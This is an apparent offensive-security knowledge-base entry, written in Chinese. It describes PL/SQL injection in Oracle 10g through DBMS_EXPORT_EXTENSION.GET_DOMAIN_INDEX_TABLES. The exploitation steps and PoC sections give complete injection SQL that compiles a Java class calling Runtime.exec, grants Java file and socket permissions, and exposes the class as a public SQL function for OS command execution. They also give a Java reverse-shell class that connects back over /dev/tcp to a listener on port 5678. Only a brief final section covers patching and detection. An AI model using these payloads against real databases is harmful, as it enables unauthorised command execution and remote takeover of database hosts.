---
id: web-generic-sqli-oracle-dbms-export-extension-java-cmd-reverse-shell
title: Oracle 10g DBMS_EXPORT_EXTENSION.GET_DOMAIN_INDEX_TABLES PL/SQL 注入执行任意 DDL：建 Java Source + grant_permission + 函数实现命令执行与 /dev/tcp 反弹 shell
type: scenario
domain: web
path: web/generic/sqli
technique: oracle-dbms-export-extension-plsql-injection-java-exec
tags:
- oracle
- plsql-injection
- dbms_export_extension
- java-source
- command-execution
- reverse-shell
- linux
- privilege-escalation
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1324
  verified_at: '2026-12-16T15:46:10+08:00'
  notes: 已对照原文 0x06 与图14-16核对：五步 DBMS_EXPORT_EXTENSION.GET_DOMAIN_INDEX_TABLES PL/SQL 注入 DDL（Java Source LinxUtil → grant_permission FilePermission → 建函数 → grant → select sys.LinxRunCMD 回显 /opt/oracle/product/10gr2/dbs）、SocketPermission + /dev/tcp 反弹 shell（图16 nc 5678 收到连接，/bin/sh ls/whoami not found）；PoC 与原文 SQL 一致（步骤1 Java Source 省略原文 readFile 方法）。原文只写目标环境为 Oracle 10g/Linux，非明确受影响版本区间，未设 affected_versions；无 CVE，无 sources 字段，路径 web/generic/sqli 合法，无比赛名；dedup 判 new，top 候选为其它注入/授权原语，差异成立。未验证点：未实机复现。
url: /docs/web/generic/sqli/web-generic-sqli-oracle-dbms-export-extension-java-cmd-reverse-shell/
draft: false
kb_aliases:
- Oracle DBMS_EXPORT_EXTENSION 注入
- GET_DOMAIN_INDEX_TABLES 注入
- Oracle Java 存储过程命令执行
- Oracle 10g 提权反弹 shell
- dbms_java.grant_permission FilePermission
- LinxRunCMD / reversetcp
---

## 一句话结论

Oracle 10g（Linux）上，只要能用 `SYS.DBMS_EXPORT_EXTENSION.GET_DOMAIN_INDEX_TABLES` 这个 SYS 包过程把 `DBMS_OUTPUT".PUT(:P1); EXECUTE IMMEDIATE ''...''` 注入进去，就能以 SYS 定义者权限执行任意 DDL/PLSQL：依次 `create or replace and compile java source`（`Runtime.getRuntime().exec()`）、`dbms_java.grant_permission` 授 `java.io.FilePermission`/`java.net.SocketPermission`、`create or replace function ... language java` 包成 SQL 函数、`grant all on ... to public`，之后 `select sys.LinxRunCMD('/bin/bash -c /usr/bin/pwd') from dual` 即以 `oracle` 系统用户执行命令（结果为 `/opt/oracle/product/10gr2/dbs`），同法可建 Java 类用 `/dev/tcp` 反弹 shell。

## 原理

- `DBMS_EXPORT_EXTENSION.GET_DOMAIN_INDEX_TABLES(FROM_SCHEMA, FROM_TABLE, FROM_TYPE, ATTR, ...)` 的第 3 个参数会被拼进一段 PL/SQL 并执行——经典的 Oracle PL/SQL 注入（10g 未修补）：传入 `DBMS_OUTPUT".PUT(:P1);EXECUTE IMMEDIATE ''DECLARE PRAGMA AUTONOMOUS_TRANSACTION;BEGIN EXECUTE IMMEDIATE ''''<任意DDL>'''';END;'';END;--` 即把字符串闭合逃出去执行。
- 该过程以 **SYS 定义者权限**运行，所以即便是低权限会话也能借它创建 Java Source、创建函数、授权——原文是用泄露的 Oracle DBA 账号（Navicat）连上再执行。
- **Java 命令执行**：`create or replace and compile java source named "LinxUtil"` 写 `runCMD(String args){ Runtime.getRuntime().exec(args) ... }`；Oracle JVM 沙箱默认禁止进程/文件，需要 `dbms_java.grant_permission('PUBLIC','SYS:java.io.FilePermission','<>','execute')`（反弹 shell 还要 `SYS:java.net.SocketPermission`、`*`）；再 `create function LinxRunCMD(p_cmd in varchar2) return varchar2 as language java name 'LinxUtil.runCMD(java.lang.String) return String'`。
- **反弹 shell**：编译类 `shell { static void run() { String[] aaa={"/bin/bash","-c","exec 9<> /dev/tcp/ATTACKER/5678;exec 0<&9;exec 1>&9 2>&1;/bin/sh"}; Runtime.getRuntime().exec(aaa);} }`，`create function reversetcp return varchar2 as language java name 'shell.run() return String'`，`select sys.reversetcp from dual` 触发连接。
- **观察到的限制**：通过 Oracle JVM 起 `/bin/sh` 时环境 PATH 极简，`ls`、`whoami` 报 `/bin/sh: ls: not found`，只能 `pwd` 等内建；想继续操作需用绝对路径（如 `/bin/ls`）或在 Java 里直接 exec 绝对路径命令。

## 触发条件

- Oracle 10g（`GET_DOMAIN_INDEX_TABLES` 注入原语在 10g 存在；更高版本/补丁后失效）；
- 攻击者已拿到可执行 SQL 的 Oracle 账号（原文来自 Navicat 解密，或 SQL 注入点），具 `CREATE PROCEDURE`/`CREATE JAVA SOURCE` 或经 SYS 定义者权限注入即可；
- 数据库主机为 Linux 且 `/dev/tcp` 可用（bash）做反弹 shell；
- 数据库装有 Java VM（`CREATE JAVA SOURCE` 可用）。

## 利用步骤

（原文 5 步 DDL 均可直接放 `EXECUTE IMMEDIATE` 内）

1. 编译 Java Source `LinxUtil`（含 `runCMD`）：
```sql
select SYS.DBMS_EXPORT_EXTENSION.GET_DOMAIN_INDEX_TABLES('FOO','BAR','DBMS_OUTPUT".PUT(:P1);EXECUTE IMMEDIATE ''DECLARE PRAGMA AUTONOMOUS_TRANSACTION;BEGIN EXECUTE IMMEDIATE ''''create or replace and compile java source named "LinxUtil" as import java.io.*; public class LinxUtil extends Object {public static String runCMD(String args){try{BufferedReader myReader= new BufferedReader(new InputStreamReader(Runtime.getRuntime().exec(args).getInputStream() ) ); String stemp,str="";while ((stemp = myReader.readLine()) != null) str +=stemp+"\n";myReader.close();return str;} catch (Exception e){return e.toString();}}}'''';END;'';END;--','SYS',0,'1',0) from dual
```
2. 赋 Java 权限：
```sql
select SYS.DBMS_EXPORT_EXTENSION.GET_DOMAIN_INDEX_TABLES('FOO','BAR','DBMS_OUTPUT".PUT(:P1);EXECUTE IMMEDIATE ''DECLARE PRAGMA AUTONOMOUS_TRANSACTION;BEGIN EXECUTE IMMEDIATE ''''begin dbms_java.grant_permission(''''''''PUBLIC'''''''', ''''''''SYS:java.io.FilePermission'''''''',''''''''<>'''''''', ''''''''execute'''''''');end;'''';END;'';END;--','SYS',0,'1',0) from dual
```
3. 建函数 `LinxRunCMD`：`... create or replace function LinxRunCMD(p_cmd in varchar2) return varchar2 as language java name ''''LinxUtil.runCMD(java.lang.String) return String''''; ...`
4. `grant all on LinxRunCMD to public`（同上注入）。
5. 执行：`select sys.LinxRunCMD('/bin/bash -c /usr/bin/pwd') from dual` → `/opt/oracle/product/10gr2/dbs`（原文截图）。
6. 反弹 shell：同法 `create or replace and compile java source named "shell"`（`/dev/tcp/192.168.88.227/5678` 写法）→ 授 `java.net.SocketPermission` → `create or replace function reversetcp return varchar2 as language java name 'shell.run() return String'` → grant → `select sys.reversetcp from dual`；攻击端 `nc -lvp 5678` 收到 `/bin/sh`。

## PoC

见上方步骤 1-6 原文 SQL 片段。反弹 shell Java 类（原文）：

```java
import java.io.*;import java.net.*;
public class shell {
  public static void run() throws Exception{
    String[] aaa={"/bin/bash","-c","exec 9<> /dev/tcp/192.168.88.227/5678;exec 0<&9;exec 1>&9 2>&1;/bin/sh"};
    Process p=Runtime.getRuntime().exec(aaa);
  }
}
```

## 变体与关联

- **Oracle Java Source 命令执行的其他入口**：`dbms_xmlquery.newcontext` 注入版见 [[web-generic-sqli-oracle-dbms-xmlquery-java-source-command-exec]]；`DBMS_JVM_EXP_PERMS` 授权版见 [[web-generic-sqli-oracle-java-source-dbms-jvm-exp-perms-command-exec]]；无 JVM 时 `CREATE LIBRARY` 外部 .so 见 [[web-generic-sqli-oracle-create-library-external-so-command-exec]]；有 SYSDBA 时 odat DBMS_SCHEDULER 见 [[pentest-privilege-escalation-oracle-sysdba-odat-dbmsscheduler]]。
- **前置凭据获取**：Navicat 注册表保存的 Oracle 连接口令解密见 [[pentest-lateral-movement-navicat-registry-password-decrypt-oracle-connect]]。
- **注意**：反弹 shell 后 `/bin/sh` 环境 PATH 缺失，`ls`/`whoami` 不可用，需绝对路径。

## 检测与防御

- 打 Oracle CPU 补丁：`DBMS_EXPORT_EXTENSION.GET_DOMAIN_INDEX_TABLES` 注入在 10.2.0.5/11.2.0.2 等后续 CPU 修复；撤销 PUBLIC 对 `DBMS_EXPORT_EXTENSION` 的执行权限，限制 `CREATE PROCEDURE`/`CREATE JAVA SOURCE`。
- 数据库账号最小权限，禁止用 DBA 账号跑业务；敏感口令不落明文/弱加密存储。
- 检测：审计日志出现含 `DBMS_EXPORT_EXTENSION`、`GET_DOMAIN_INDEX_TABLES`、`DBMS_OUTPUT".PUT` 的 SQL；异常 `CREATE JAVA SOURCE`/`dbms_java.grant_permission`；数据库主机向外的 /dev/tcp 连接。
